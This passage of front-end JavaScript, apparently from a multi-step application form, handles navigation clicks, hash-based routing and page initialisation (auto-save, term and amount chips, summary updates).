  goToStep(1, { updateHash: false });
}

$$('[data-nav="apply"]').forEach(el => {
  el.addEventListener('click', e => { e.preventDefault(); navigateToApply(); });
});
$$('[data-nav="home"]').forEach(el => {
  el.addEventListener('click', e => {
    e.preventDefault();
    history.replaceState(null, '', '#/');
    setView('home');
  });
});
$$('[data-scroll]').forEach(el => {
  el.addEventListener('click', e => {
    e.preventDefault();
    const id = el.getAttribute('href');
    setView('home');
    const target = document.querySelector(id);
    if (target) target.scrollIntoView({ behavior: 'smooth' });
  });
});

window.addEventListener('hashchange', handleRoute);

/* ============================================================
   INIT
   ============================================================ */
(function init(){
  bindAutoSave();
  handleRoute();
  syncTermChips();
  syncAmountChip();
  updateSummary();
})();